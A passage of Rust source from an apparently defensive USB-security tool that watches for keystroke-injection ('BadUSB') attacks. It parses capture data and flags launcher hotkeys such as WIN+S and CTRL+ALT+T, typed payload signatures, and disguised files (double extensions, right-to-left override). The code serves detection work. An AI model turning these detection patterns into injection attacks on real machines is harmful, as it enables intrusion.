                    "CTRL+ESC",
                    "CTRL+SHIFT+ENTER",
                    "CTRL+SHIFT+ESC",
                    "WIN+S",
                    "CTRL+ALT+T",
                ];
                if LAUNCH.contains(&text) && self.launchers.len() < 16 {
                    self.launchers.insert(text.to_string());
                }
                // What it typed, line by line, against payload families.
                let mut ch = text.chars();
                match (ch.next(), ch.next()) {
                    (Some(c), None) if self.line.len() < 8192 => self.line.push(c),
                    _ if text == "ENTER" || self.line.len() >= 8192 => {
                        for sign in payload_signs(&self.line) {
                            self.payload.insert(sign);
                        }
                        self.line.clear();
                    }
                    _ => {}
                }
                if self.typed.len() < MAX_TYPED_BYTES {
                    let mut ch = text.chars();
                    match (ch.next(), ch.next()) {
                        (Some(c), None) if !hidden_char(c) => self.typed.push(c),
                        (Some(c), None) => self.typed.push_str(&format!("[U+{:04X}]", c as u32)),
                        _ => {
                            let k: String = clean_name(text).chars().take(24).collect();
                            self.typed.push_str(&format!("[{k}]"));
                            if text == "ENTER" {
                                self.typed.push('\n');
                            }
                        }
                    }
                }
            }
            "STATUS" => {
                self.live = true;
                self.status = clean_text(text, MAX_STATUS_CHARS);
                self.notes.push(self.status.clone());
            }
            "MOUSE" | "RAW" | "KMSG" => self.notes.push(clean_text(text, MAX_STATUS_CHARS)),
            "AV" => {
                self.av_requested = true;
                let f: Vec<&str> = text.splitn(4, '\t').collect();
                match (
                    f.first().and_then(|x| x.parse::<u16>().ok()),
                    f.get(1).and_then(|x| x.parse::<usize>().ok()),
                    f.get(2),
                    f.get(3),
                ) {
                    (Some(u), Some(v), Some(p), Some(t)) => {
                        // Counted whatever happens to the line itself.
                        if self.av_hits.len() < MAX_AV_UNITS || self.av_hits.contains_key(&u) {
                            *self.av_hits.entry(u).or_default() += 1;
                        } else {
                            self.av_dropped += 1;
                        }
                        let hit = (u, v, p.to_string(), clean_name(t));
                        if self.av_seen.contains(&hit) {
                            // Scanned again by hand: already known.
                        } else if self.av.len() < MAX_AV {
                            self.av_seen.insert(hit.clone());
                            self.av.push(hit);
                        } else {
                            self.av_dropped += 1;
                        }
                    }
                    // A detection we can't read is still a detection somewhere.
                    _ => self.av_dropped += 1,
                }
            }
            "AVOK" => {
                self.av_requested = true;
                let f: Vec<&str> = text.splitn(3, '\t').collect();
                if let (Some(u), Some(v), Some(p)) = (
                    f.first().and_then(|x| x.parse::<u16>().ok()),
                    f.get(1).and_then(|x| x.parse::<usize>().ok()),
                    f.get(2),
                ) {
                    // Past the cap a file just looks unscanned.
                    if self.av_ok.len() < MAX_AV_OK {
                        self.av_ok.insert((u, v, p.to_string()));
                    }
                }
            }
            "AVDONE" => {
                self.av_requested = true;
                if let Some((u, d)) = AvDone::parse(text) {
                    self.av_units_pending.remove(&u);
                    if self.av_done.len() < MAX_AV_UNITS || self.av_done.contains_key(&u) {
                        self.av_done.insert(u, d);
                    }
                }
            }
            "CONTENT" => {
                // id, offset, hex: only the preview asked for last, in order.
                let f: Vec<&str> = text.splitn(3, '\t').collect();
                if let (Some(p), Some(id), Some(off), Some(hex)) = (
                    self.preview.as_mut(),
                    f.first(),
                    f.get(1).and_then(|x| x.parse::<usize>().ok()),
                    f.get(2),
                ) {
                    if p.id == *id && !p.done && off == p.bytes.len() && hex.len() % 2 == 0 {
                        let room = super::files::PREVIEW_MAX.saturating_sub(p.bytes.len());
                        let bytes: Vec<u8> = (0..hex.len())
                            .step_by(2)
                            .filter_map(|i| u8::from_str_radix(hex.get(i..i + 2)?, 16).ok())
                            .take(room)
                            .collect();
                        p.bytes.extend(bytes);
                    }
                }
            }
            "FILEINFO" => {
                let f: Vec<&str> = text.splitn(3, '\t').collect();
                if let (Some(p), Some(id), Some(k), Some(v)) =
                    (self.preview.as_mut(), f.first(), f.get(1), f.get(2))
                {
                    if p.id == *id && p.ondisk.len() < 32 {
                        p.ondisk.push((clean_name(k), clean_text(v, 300)));
                    }
                }
            }
            "CONTENTEND" => {
                let f: Vec<&str> = text.splitn(4, '\t').collect();
                if let (Some(p), Some(id)) = (self.preview.as_mut(), f.first()) {
                    if p.id == *id {
                        p.size = f.get(1).and_then(|x| x.parse().ok()).unwrap_or(0);
                        p.status = clean_text(f.get(3).copied().unwrap_or(""), 200);
                        p.done = true;
                    }
                }
            }
            "PROBE" => {
                let mut f = text.splitn(3, '\t');
                let (topic, result, detail) = (
                    clean_name(f.next().unwrap_or("")),
                    clean_name(f.next().unwrap_or("")),
                    clean_text(f.next().unwrap_or(""), MAX_NOTE_CHARS),
                );
                // The first line of every (topic, result) is always kept, so no flood of one
                // kind can push out another that feeds the verdict; hidden strings keep 64.
                let seen_kind = self
                    .probes
                    .iter()
                    .filter(|(t, r, _)| *t == topic && *r == result)
                    .count();
                let room = if topic == "strings" && result == "hidden" {
                    64
                } else {
                    1
                };
                let kinds = self
                    .probes
                    .iter()
                    .map(|(t, r, _)| (t.as_str(), r.as_str()))
                    .collect::<BTreeSet<_>>()
                    .len();
                if seen_kind < room && (seen_kind > 0 || kinds < 128) {
                    self.probes.push((topic, result, detail));
                }
            }
            "KEYSTATS" => {
                if let Some(k) = KeyStats::parse(text) {
                    self.keystats = Some(k);
                }
            }
            "AVSEL" => {
                let f: Vec<&str> = text.split('\t').collect();
                if let Some(u) = f.first().and_then(|x| x.parse::<u16>().ok()) {
                    let n = |i: usize| f.get(i).and_then(|x| x.parse::<usize>().ok()).unwrap_or(0);
                    if self.av_sel.len() < MAX_AV_UNITS || self.av_sel.contains_key(&u) {
                        self.av_sel
                            .insert(u, (n(1), n(2), f.get(3) == Some(&"true")));
                    }
                    self.av_pending.retain(|x| x.0 != u);
                }
            }
            "FORMATREADY" => {
                let f: Vec<&str> = text.split('\t').collect();
                if let (Some(u), Some(code), Some(b), Some(bs)) = (
                    f.first().and_then(|x| x.parse::<u16>().ok()),
                    f.get(1)
                        .filter(|c| c.len() == 32 && c.bytes().all(|b| b.is_ascii_hexdigit())),
                    f.get(2).and_then(|x| x.parse::<u64>().ok()),
                    f.get(3).and_then(|x| x.parse::<u32>().ok()),
                ) {
                    if self.format_offers.len() < 64 {
                        self.format_offers.insert(u, (code.to_string(), b, bs));
                    }
                }
            }
            "FORMATDONE" => {
                let f: Vec<&str> = text.splitn(5, '\t').collect();
                if let Some(u) = f.first().and_then(|x| x.parse::<u16>().ok()) {
                    let r = FormatResult {
                        outcome: clean_text(f.get(1).copied().unwrap_or(""), 40),
                        verified: f.get(2) == Some(&"true"),
                        bytes: f.get(3).and_then(|x| x.parse().ok()).unwrap_or(0),
                        notes: f
                            .get(4)
                            .map(|n| {
                                n.split(" | ")
                                    .take(32)
                                    .map(|x| clean_text(x, MAX_NOTE_CHARS))
                                    .collect()
                            })
                            .unwrap_or_default(),
                    };
                    // What the unit held before is gone (or in doubt): its old listing goes;
                    // the helper lists it again right after.
                    self.forget_unit(u);
                    self.format_offers.remove(&u);
                    self.format_results.insert(u, r);
                }
            }
            "AVSKIP" => {
                self.av_requested = true;
                let mut f = text.splitn(2, '\t');
                if let Some(u) = f.next().and_then(|x| x.parse::<u16>().ok()) {
                    self.av_pending.retain(|x| x.0 != u);
                    self.av_units_pending.remove(&u);
                    if self.av_skip.len() < MAX_AV_UNITS || self.av_skip.contains_key(&u) {
                        let why = clean_text(f.next().unwrap_or(""), MAX_STATUS_CHARS);
                        self.av_skip.insert(u, why);
                    }
                }
            }
            "ATTACHED" => {
                self.live = true;
                self.status = clean_text(
                    &format!("attached in the VM: {}", text.replace('\t', "  ")),
                    MAX_STATUS_CHARS,
                );
                self.notes.push(self.status.clone());
            }
            "NET" => {
                let mut f = text.splitn(3, '\t');
                let (proto, sum, flags) = (
                    clean_name(f.next().unwrap_or("")),
                    clean_text(f.next().unwrap_or(""), MAX_NET_CHARS),
                    f.next().unwrap_or(""),
                );
                if self.implant_net.is_none() {
                    self.implant_net = implant_pool(&sum);
                }
                let flags: Vec<String> = flags
                    .split(',')
                    .map(clean_name)
                    .filter(|x| !x.is_empty())
                    .take(MAX_FLAGS)
                    .collect();
                for fl in &flags {
                    if self.net_flags.len() < MAX_NET_FLAGS
                        || VERDICT_NET_FLAGS.contains(&fl.as_str())
                    {
                        self.net_flags.insert(fl.clone());
                    }
                }
                if self.net.len() >= MAX_NET_LINES {
                    self.net.drain(..500);
                }
                self.net.push(if flags.is_empty() {
                    format!("{proto}  {sum}")
                } else {
                    format!("{proto}  {sum}  [{}]", flags.join(","))
                });
            }
            "SERIAL" => {
                if self.serial.len() < MAX_SERIAL_BYTES {
                    let room = MAX_SERIAL_BYTES - self.serial.len();
                    self.serial.push_str(&clean_text(text, room));
                    self.serial.push('\n');
                }
            }
            "DISK" => match CapDisk::parse(text) {
                Some(d) => {
                    if let Some(i) = self.disks.iter().position(|x| x.unit == d.unit) {
                        // One unit reported twice: its listings may be mixed. Never let the
                        // second report clear the first one's error.
                        self.mark_incomplete(Some(d.unit));
                        let note = format!(
                            "{} was reported twice; what is listed for it may be mixed",
                            unit_label(d.unit)
                        );
                        let old = &mut self.disks[i];
                        if !d.error.is_empty() && old.error != d.error {
                            old.error = if old.error.is_empty() {
                                d.error
                            } else {
                                clean_text(&format!("{}; {}", old.error, d.error), 2000)
                            };
                        }
                        self.push_note(note, true);
                    } else if self.disks.len() < MAX_DISKS {
                        self.disks.push(d);
                    } else {
                        self.not_kept += 1;
                    }
                }
                None => self.not_kept += 1,
            },
            "VOL" => match CapVolume::parse(text) {
                Some(v) if self.volumes.len() < MAX_VOLUMES => self.volumes.push(v),
                _ => self.not_kept += 1,
            },
            "VMETA" => {
                let f: Vec<&str> = text.splitn(4, '\t').collect();
                if let (Some(u), Some(i), Some(k), Some(v)) = (
                    f.first().and_then(|x| x.parse::<u16>().ok()),
                    f.get(1).and_then(|x| x.parse::<usize>().ok()),
                    f.get(2),
                    f.get(3),
                ) {
                    if let Some(vol) = self
                        .volumes
                        .iter_mut()
                        .find(|x| x.unit == u && x.index == i)
                    {
                        if vol.meta.len() < MAX_VMETA {
                            vol.meta.push((clean_name(k), clean_name(v)));
                        }
                    }
                }
            }
            "GAP" => match CapGap::parse(text) {
                Some(g) if self.gaps.len() < MAX_GAPS => self.gaps.push(g),
                _ => self.not_kept += 1,
            },
            "FILE" => match CapFile::parse(text) {
                Some(f)
                    if self.files.len() < MAX_FILES
                        && f.path.len() <= MAX_PATH_BYTES
                        && self.files_bytes + f.path.len() <= MAX_FILE_BYTES =>
                {
                    self.files_bytes += f.path.len();
                    let flag = |x: &str| f.flags.iter().any(|g| g == x);
                    if (flag("ads") && (flag("executable") || flag("script")))
                        || flag("hidden-in-metafile")
                        || flag("double-extension")
                        || flag("rtl-override")
                    {
                        self.worm_files = true;
                    }
                    if f.flags.iter().any(|g| {
                        !["zone-id", "deleted", "hidden-partition", "alt-name"]
                            .contains(&g.as_str())
                    }) {
                        self.odd_files = true;
                    }
                    self.shortcut_files |= flag("shortcut");
                    self.hidden_dirs |= flag("hidden-dir");
                    std::sync::Arc::make_mut(&mut self.files).push(f)
                }
                Some(_) => self.files_dropped += 1,
                // A file line we can't read is a file we can't show (on some unit).
                None => self.mark_incomplete(None),
            },
            "NOTE" | "INCOMPLETE" => {
                let t = clean_text(text, MAX_NOTE_CHARS);
                let inc = kind == "INCOMPLETE" || t.contains("incomplete: ");
                if inc {
                    // Only the helper's own fixed beginnings mark a keystroke gap (device
                    // text never comes first); anything else stays an incomplete listing, so
                    // a misfiled line can only add a warning, never remove one.
                    if keystroke_gap(&t) {
                        if self.keys_incomplete.is_none() {
                            self.keys_incomplete = Some(t.clone());
                        }
                    } else {
                        self.mark_incomplete(unit_of_note(&t));
                    }
                }
                self.push_note(t, kind == "INCOMPLETE");
            }
            "DROPPED" => {
                let mut f = text.split('\t');
                let mut n = || f.next().and_then(|x| x.parse::<u64>().ok()).unwrap_or(0);
                let (pkts, lines) = (n(), n());
                self.pkts_dropped = self.pkts_dropped.saturating_add(pkts);
                self.lines_dropped = self.lines_dropped.saturating_add(lines);
            }
            "DONE" | "ERROR" => {
                self.live = false;
                self.failed = kind == "ERROR";
                self.status = clean_text(text, MAX_STATUS_CHARS);
                self.notes.push(self.status.clone());
            }
            "END" => {
                // The helper exited.
                self.live = false;
                self.av_pending.clear();
                self.av_units_pending.clear();
            }
            _ => {}
        }
        if self.notes.len() > MAX_ACTIVITY {
            self.notes.drain(..100);
        }
    }

    /// The listing is incomplete, on `unit` when it is known.
    fn mark_incomplete(&mut self, unit: Option<u16>) {
        self.incomplete = true;
        match unit {
            Some(u)
                if self.incomplete_units.len() < MAX_AV_UNITS
                    || self.incomplete_units.contains(&u) =>
            {
                self.incomplete_units.insert(u);
            }
            _ => self.incomplete_unattributed = true,
        }
    }

    /// Whether everything on `unit` was listed and kept: no read error, nothing the reader
    /// called incomplete on it (or on no unit in particular), and nothing this side dropped.
    pub fn unit_listing_complete(&self, unit: u16) -> bool {
        !self.incomplete_unattributed
            && !self.incomplete_units.contains(&unit)
            && self.files_dropped == 0
            && self.not_kept == 0
            && self.lines_dropped == 0
            && !self
                .disks
                .iter()
                .any(|d| d.unit == unit && !d.error.is_empty())
    }

    /// A storage note; the reasons a listing is incomplete get room past the cap.
    fn push_note(&mut self, t: String, incomplete: bool) {
        if self.disk_notes.len() < MAX_DISK_NOTES
            || (incomplete && self.disk_notes.len() < 2 * MAX_DISK_NOTES)
        {
            self.disk_notes.push(t);
        } else {
            self.notes_dropped += 1;
        }
    }
}

/// An INCOMPLETE line the capture's keyboard path wrote: "keystrokes ...", "suspicious
/// rollover...", or "interface <n> pipe <hex> reader ..." (a HID pipe reader that stopped).
fn keystroke_gap(t: &str) -> bool {
    if t.starts_with("keystrokes ") || t.starts_with("suspicious rollover") {
        return true;
    }
    let w: Vec<&str> = t.split(' ').take(5).collect();
    matches!(w.as_slice(), ["interface", n, "pipe", h, "reader"]
        if !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit())
            && h.len() == 2 && h.bytes().all(|b| b.is_ascii_hexdigit()))
}

impl CapDisk {
    fn parse(t: &str) -> Option<CapDisk> {
        let f: Vec<&str> = t.split('\t').collect();
        Some(CapDisk {
            unit: f.first()?.parse().ok()?,
            vendor: clean_name(f.get(1)?),
            product: clean_name(f.get(2)?),
            revision: clean_name(f.get(3)?),
            blocks: f.get(4)?.parse().unwrap_or(0),
            block_size: f.get(5)?.parse().unwrap_or(0),
            device_type: f.get(6)?.parse().unwrap_or(0),
            removable: f.get(7) == Some(&"true"),
            error: f
                .get(8)
                .map(|s| clean_text(s, MAX_STATUS_CHARS))
                .unwrap_or_default(),
        })
    }
}

impl CapVolume {
    fn parse(t: &str) -> Option<CapVolume> {
        let f: Vec<&str> = t.split('\t').collect();
        Some(CapVolume {
            unit: f.first()?.parse().ok()?,
            index: f.get(1)?.parse().ok()?,
            scheme: clean_name(f.get(2)?),
            part_type: clean_name(f.get(3)?),
            fs: clean_name(f.get(4)?),
            start: f.get(5)?.parse().unwrap_or(0),
            sectors: f.get(6)?.parse().unwrap_or(0),
            label: f.get(7).map(|s| clean_name(s)).unwrap_or_default(),
            hidden: f.get(8) == Some(&"true"),
            part_name: f.get(9).map(|s| clean_name(s)).unwrap_or_default(),
            meta: Vec::new(),
        })
    }
}

impl CapGap {
    fn parse(t: &str) -> Option<CapGap> {
        let f: Vec<&str> = t.split('\t').collect();
        Some(CapGap {
            unit: f.first()?.parse().ok()?,
            start: f.get(1)?.parse().ok()?,
            sectors: f.get(2)?.parse().ok()?,
            kind: clean_name(f.get(3)?),
            nonzero: f.get(4) == Some(&"true"),
            sampled: f.get(5).and_then(|v| v.parse().ok()).unwrap_or(0),
        })
    }
}

impl CapFile {
    fn parse(t: &str) -> Option<CapFile> {
        let f: Vec<&str> = t.split('\t').collect();
        Some(CapFile {
            unit: f.first()?.parse().ok()?,
            volume: f.get(1)?.parse().ok()?,
            path: f.get(2)?.to_string(),
            dir: f.get(3) == Some(&"true"),
            size: f.get(4)?.parse().unwrap_or(0),
            hidden: f.get(5) == Some(&"true"),
            system: f.get(6) == Some(&"true"),
            modified: f.get(7).map(|s| clean_name(s)).unwrap_or_default(),
            flags: f
                .get(8)
                .map(|s| {
                    s.split(',')
                        .map(clean_name)
                        .filter(|x| !x.is_empty())
                        .take(MAX_FLAGS)
                        .collect()
                })
                .unwrap_or_default(),
            created: f.get(9).map(|s| clean_name(s)).unwrap_or_default(),
            accessed: f.get(10).map(|s| clean_name(s)).unwrap_or_default(),
            attrs: f.get(11).map(|s| clean_name(s)).unwrap_or_default(),
            deleted: f.get(12) == Some(&"true"),
        })
    }
}

/// IfaceClass as an orderable key.
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub struct IfaceClassKey(pub u8);

impl IfaceClassKey {
    pub fn of(c: IfaceClass) -> Self {
        IfaceClassKey(c as u8)
    }
}

impl DeviceEntry {
    pub fn new(id: String, origin: Origin, first_seen: String, dirty_since: u64) -> DeviceEntry {
        DeviceEntry {
            id,
            origin,
            present: true,
            first_seen,
            surfaces: BTreeSet::new(),
            report: None,
            inspecting: false,
            dirty_since: Some(dirty_since),
            identity_changed: None,
            keys_while_held: 0,
            burst: None,
            held_keyboard: false,
            letters: String::new(),
            gone_at: None,
            switched_off: false,
            capture: None,
            base_risk: None,
            seen_applied: None,
            gone_tick: None,
            replug_from: None,
            serial_twin: None,
        }
    }

    /// Everything seen about it beyond its descriptors: the capture, and what the device list
    /// knows (re-plugs, shared serials). None when there is nothing.
    pub fn seen(&self) -> Option<crate::device::risk::Seen> {
        let mut s = self.capture.as_ref().map(CaptureView::seen);
        if self.replug_from.is_some() || self.serial_twin.is_some() {
            let x = s.get_or_insert_with(Default::default);
            x.replugged_from.clone_from(&self.replug_from);
            x.serial_twin.clone_from(&self.serial_twin);
        }
        if let (Some(c), Some(r), Some(x)) = (&self.capture, &self.report, s.as_mut()) {
            x.fake_capacity = fake_capacity(r, c);
            x.brand_mismatch = brand_mismatch(r, c);
        }
        s
    }

    /// Lays what the capture saw over the descriptors' verdict, when that changed: the badge,
    /// the Overview, the Dump, the list and an export all read `report.risk`.
    pub fn refresh_verdict(&mut self) {
        let Some(rep) = self.report.as_mut() else {
            return;
        };
        let base = self
            .base_risk
            .get_or_insert_with(|| rep.risk.clone())
            .clone();
        let seen = {
            let me: &DeviceEntry = &*self;
            me.seen()
        };
        if seen == self.seen_applied {
            return;
        }
        let Some(rep) = self.report.as_mut() else {
            return;
        };
        let base = &base;
        let risk = match &seen {
            Some(s) => crate::device::risk::with_seen(base, s),
            None => base.clone(),
        };
        Arc::make_mut(rep).risk = risk;
        self.seen_applied = seen;
    }
    pub fn title(&self) -> String {
        self.report
            .as_ref()
            .map(|r| r.title.clone())
            .unwrap_or_else(|| short_id(&self.id))
    }
    pub fn behaviour(&self) -> Behaviour {
        Behaviour {
            is_new: self.origin == Origin::New,
            keys_while_held: self.keys_while_held,
            typing_burst: self.burst.is_some(),
            burst_avg_ms: self.burst.map(|b| b.1),
        }
    }
}

/// "VID:PID" of an instance ID (timeline details), or the ID itself.
pub fn vid_pid_of(id: &str) -> String {
    let (v, p, _) = device::report::parse_ids(id);
    match (v, p) {
        (Some(v), Some(p)) => format!("{v:04X}:{p:04X}"),
        _ => id.to_string(),
    }
}

pub fn short_id(id: &str) -> String {
    let (v, p, _) = device::report::parse_ids(id);
    match (v, p) {
        (Some(v), Some(p)) => format!("USB device {v:04X}:{p:04X}"),
        _ => id.to_string(),
    }
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum RowIcon {
    Check,
    Info,
    Warn,
    Danger,
    Lock,
    ArrowIn,
    ArrowOut,
    Volume,
    Keycap,
    Shield,
}

pub struct TimelineRow {
    pub clock: String,
    pub stamp: String,
    pub icon: RowIcon,
    pub title: String,
    pub detail: String,
    pub tone: u8, // 0 normal, 1 caution, 2 danger, 3 good
}

pub struct Hold {
    /// Keys that got through just before the hold (memory only).
    pub slipped: Vec<KeyEvent>,
    pub reason: BlockReason,
    pub started_clock: String,
    pub started_tick: u64,
    pub ended_clock: Option<String>,
    pub keys: Vec<KeyEvent>,
    pub threat: bool,
    pub released: bool,
    /// Decoded view of `keys`, rebuilt only when keys were added (drawn every frame).
    cache: RefCell<HoldStats>,
}

#[derive(Default)]
struct HoldStats {
    len: usize,
    tokens: Rc<Vec<Token>>,
    downs: usize,
    median: Option<u64>,
}

impl Hold {
    pub fn new(
        reason: BlockReason,
        started_clock: String,
        started_tick: u64,
        slipped: Vec<KeyEvent>,
    ) -> Hold {
        Hold {
            slipped,
            reason,
            started_clock,
            started_tick,
            ended_clock: None,
            keys: Vec::new(),
            threat: reason.is_threat(),
            released: false,
            cache: RefCell::default(),
        }
    }
    fn stats(&self) -> std::cell::Ref<'_, HoldStats> {
        if self.cache.borrow().len != self.keys.len() {
            let downs: Vec<u64> = self.keys.iter().filter(|k| !k.up).map(|k| k.tick).collect();
            let median = (downs.len() >= 3).then(|| {
                let mut gaps: Vec<u64> = downs
                    .windows(2)
                    .map(|w| w[1].saturating_sub(w[0]))
                    .collect();
                gaps.sort_unstable();
                gaps[gaps.len() / 2]
            });
            *self.cache.borrow_mut() = HoldStats {
                len: self.keys.len(),
                tokens: Rc::new(keymap::decode(&self.keys)),
                downs: downs.len(),
                median,
            };
        }
        self.cache.borrow()
    }
    pub fn tokens(&self) -> Rc<Vec<Token>> {
        self.stats().tokens.clone()
    }
    pub fn keydowns(&self) -> usize {
        self.stats().downs
    }
    /// Median gap between key-downs (ms), from the hook's tick stamps.
    pub fn median_gap_ms(&self) -> Option<u64> {
        self.stats().median
    }
}

pub struct Toast {
    pub title: String,
    pub body: String,
    pub tone: u8,
    pub at: u64,
    pub show_keys: bool,
}

pub struct Model {
    pub devices: Vec<DeviceEntry>,
    pub selected: Option<String>,
    pub timeline: VecDeque<TimelineRow>,
    pub hold: Option<Hold>,
    pub last_hold: Option<Hold>,
    pub unlock_code: Option<u32>,
    pub selftest: Option<(bool, String, bool)>,
    pub hook_ok: bool,
    pub watch_ok: bool,
    pub baseline: usize,
    pub armed_clock: Option<String>,
    pub toast: Option<Toast>,
    pub takeover: bool,
    pub muted: bool,
    pub events_total: usize,
    pub notes: Vec<String>,
    pub trusted_now: Vec<String>,
    pub gate: crate::gate::GateState,
    /// Slipped keys that arrived before their hold's BlockStart event.
    pub pending_slipped: Vec<KeyEvent>,
    pub gate_busy: bool,
    /// USB transfers seen by captures (newest last, at most 50 000), and how many ever.
    pub packets: VecDeque<Packet>,
    pub packets_total: u64,
    /// Data bytes held in `packets`.
    pub packet_bytes: usize,
    pub gate_polled: u64,
    /// Devices the user chose to keep blocked this session (the card collapses).
    pub gate_dismissed: BTreeSet<String>,
    /// Devices already announced (window brought forward once per device).
    pub gate_announced: BTreeSet<String>,
    /// The device an approval is running for, and the last outcome per device.
    pub gate_inflight: Option<String>,
    pub gate_outcome: Option<(String, bool, String)>,
    /// Storage hardening state (registry), polled with the gate state.
    pub hardening_on: bool,
    /// Sample data (`--demo`): nothing is polled or re-inspected.
    pub frozen: bool,
    /// Removed from the list while still plugged in (upper-case IDs): interface churn does not
    /// bring them back; unplugging and plugging in again does.
    hidden: BTreeSet<String>,
    /// Trusted with right-click "Trust" but without a unique serial: until it is unplugged
    /// (upper-case IDs; not saved).
    pub trusted_session: BTreeSet<String>,
    req_tx: Sender<(String, Behaviour)>,
    res_rx: Receiver<(String, Arc<DeviceReport>)>,
}

impl Model {
    /// The live model: present USB devices, inspected on a worker thread.
    pub fn new(ctx: eframe::egui::Context) -> Model {
        let mut m = Model::blank(ctx);
        m.gate = crate::gate::state();
        m.hardening_on = crate::hardening::Toggle::ALL.iter().all(|t| t.is_on());
        let clock = crate::win::local_clock()[..5].to_string();
        for id in device::present_usb_devices() {
            m.devices
                .push(DeviceEntry::new(id, Origin::Baseline, clock.clone(), 0));
        }
        m.selected = m.devices.first().map(|d| d.id.clone());
        m
    }

    /// An empty model that reads nothing from the system (filled by the caller).
    pub fn blank(ctx: eframe::egui::Context) -> Model {
        let (req_tx, req_rx) = channel::<(String, Behaviour)>();
        let (res_tx, res_rx) = channel::<(String, Arc<DeviceReport>)>();
        let _ = std::thread::Builder::new()
            .name("notsobadusb-inspect".into())
            .spawn(move || {
                while let Ok((id, b)) = req_rx.recv() {
                    let r = Arc::new(device::inspect(&id, &b));
                    if res_tx.send((id, r)).is_err() {
                        break;
                    }
                    ctx.request_repaint();
                }
            });
        Model {
            devices: Vec::new(),
            selected: None,
            timeline: VecDeque::new(),
            hold: None,
            last_hold: None,
            unlock_code: None,
            selftest: None,
            hook_ok: false,
            watch_ok: false,
            baseline: 0,
            armed_clock: None,
            toast: None,
            takeover: false,
            muted: false,
            events_total: 0,
            notes: Vec::new(),
            trusted_now: Vec::new(),
            gate: crate::gate::GateState::default(),
            pending_slipped: Vec::new(),
            gate_busy: false,
            packets: VecDeque::new(),
            packets_total: 0,
            packet_bytes: 0,
            gate_polled: tick_ms(),
            gate_dismissed: BTreeSet::new(),
            gate_announced: BTreeSet::new(),
            gate_inflight: None,
            gate_outcome: None,
            hardening_on: false,
            frozen: false,
            hidden: BTreeSet::new(),
            trusted_session: BTreeSet::new(),
            req_tx,
            res_rx,
        }
    }

    /// Takes a device off the list. If it was selected, the next one is selected. A device
    /// that is still plugged in comes back when it is plugged in again.
    pub fn remove_device(&mut self, id: &str) {
        let Some(i) = self
            .devices
            .iter()
            .position(|d| d.id.eq_ignore_ascii_case(id))
        else {
            return;
        };
        let d = self.devices.remove(i);
        if d.present {
            self.hidden.insert(d.id.to_uppercase());
        }
        if self
            .selected
            .as_deref()
            .is_some_and(|s| s.eq_ignore_ascii_case(id))
        {
            self.selected = self
                .devices
                .get(i)
                .or_else(|| self.devices.last())
                .map(|d| d.id.clone());
        }
    }

    pub fn device(&self, id: &str) -> Option<&DeviceEntry> {
        self.devices.iter().find(|d| d.id.eq_ignore_ascii_case(id))
    }
    pub fn device_mut(&mut self, id: &str) -> Option<&mut DeviceEntry> {
        self.devices
            .iter_mut()
            .find(|d| d.id.eq_ignore_ascii_case(id))
    }
    pub fn selected_device(&self) -> Option<&DeviceEntry> {
        self.selected.as_deref().and_then(|s| self.device(s))
    }

    fn push_row(
        &mut self,
        s: &Stamped,
        icon: RowIcon,
        title: impl Into<String>,
        detail: impl Into<String>,
        tone: u8,
    ) {
        self.timeline.push_front(TimelineRow {
            clock: s.clock.clone(),
            stamp: s.stamp.clone(),
            icon,
            title: title.into(),
            detail: detail.into(),
            tone,
        });
        if self.timeline.len() > 500 {
            self.timeline.pop_back();
        }
    }

    /// Re-inspect devices whose state settled; collect finished reports.
    /// What other devices say about `id`: something else left its port seconds before it
    /// came; another ID carried its serial number.
    fn cross_check(&mut self, id: &str) {
        let Some(me) = self.device(id).and_then(|d| d.report.clone()) else {
            return;
        };
        let now = tick_ms();
        let mine = me.vid.zip(me.pid);
        let mut replug = None;
        let mut twin = None;
        for d in self.devices.iter().filter(|d| d.id != id) {
            let Some(r) = &d.report else { continue };
            let other = r.vid.zip(r.pid);
            if other == mine {
                continue;
            }
            let who = match r
                .vid
                .zip(r.pid)
                .and_then(|(v, p)| crate::device::kind::bootloader(v, p))
            {
                // A board's bootloader hands over to its program, under another ID.
                Some(b) => format!("{} ({}, {b})", r.title, r.vid_pid()),
                None => format!("{} ({})", r.title, r.vid_pid()),
            };
            if !d.present
                && d.gone_tick.is_some_and(|t| now.saturating_sub(t) < 20_000)
                && r.location.is_some()
                && r.location == me.location
            {
                replug = Some(who.clone());
            }
            if let (Some(a), Some(b)) = (&me.serial, &r.serial) {
                if a.len() >= 6 && a == b {
                    twin = Some(who);
                }
            }
        }
        if let Some(d) = self.device_mut(id) {
            if replug.is_some() {
                d.replug_from = replug;
            }
            if twin.is_some() {
                d.serial_twin = twin;
            }
        }
    }

    pub fn pump(&mut self) {
        while let Ok((id, r)) = self.res_rx.try_recv() {
            if let Some(d) = self.device_mut(&id) {
                d.inspecting = false;
                d.base_risk = Some(r.risk.clone());
                d.seen_applied = None;
                d.report = Some(r);
            }
            self.cross_check(&id);
        }
        for d in self.devices.iter_mut() {
            d.refresh_verdict();
        }
        if self.frozen {
            return;
        }
        let now = tick_ms();
        // Gate status follows outside changes too (boot self-test, tamper, helper cleanup).
        if !self.gate_busy && now.saturating_sub(self.gate_polled) >= 3_000 {
            self.gate_polled = now;
            self.gate = crate::gate::state();
            self.hardening_on = crate::hardening::Toggle::ALL.iter().all(|t| t.is_on());
        }
        let mut todo = Vec::new();
        for d in self.devices.iter_mut() {
            if d.inspecting || !d.present {
                continue;
            }
            if let Some(t) = d.dirty_since {
                if now.saturating_sub(t) >= 500 {
                    d.dirty_since = None;
                    d.inspecting = true;
                    todo.push((d.id.clone(), d.behaviour()));
                }
            }
        }
        for t in todo {
            let _ = self.req_tx.send(t);
        }
    }

    pub fn needs_pump(&self) -> bool {
        !self.frozen
            && self
                .devices
                .iter()
                .any(|d| d.inspecting || (d.present && d.dirty_since.is_some()))
    }

    pub fn reinspect(&mut self, id: &str) {
        if let Some(d) = self.device_mut(id) {
            d.dirty_since = Some(0);
        }
    }

    pub fn apply(&mut self, s: Stamped) {
        self.events_total += 1;
        match &s.ev {
            Event::Armed { baseline } => {
                self.baseline = *baseline;
                self.armed_clock = Some(s.clock[..5].to_string());
                for d in self.devices.iter_mut() {
                    if d.present {
                        d.origin = Origin::Baseline;
                    }
                }
                self.push_row(
                    &s,
                    RowIcon::Shield,
                    "Shield armed",
                    format!("{baseline} devices"),
                    3,
                );
            }
            Event::Disarmed => {
                self.armed_clock = None;
                self.unlock_code = None;
                self.takeover = false;
                for d in self.devices.iter_mut() {
                    d.held_keyboard = false;
                }
                self.push_row(&s, RowIcon::Info, "Shield off", "", 1);
            }
            Event::HookInstalled { ok, err } => {
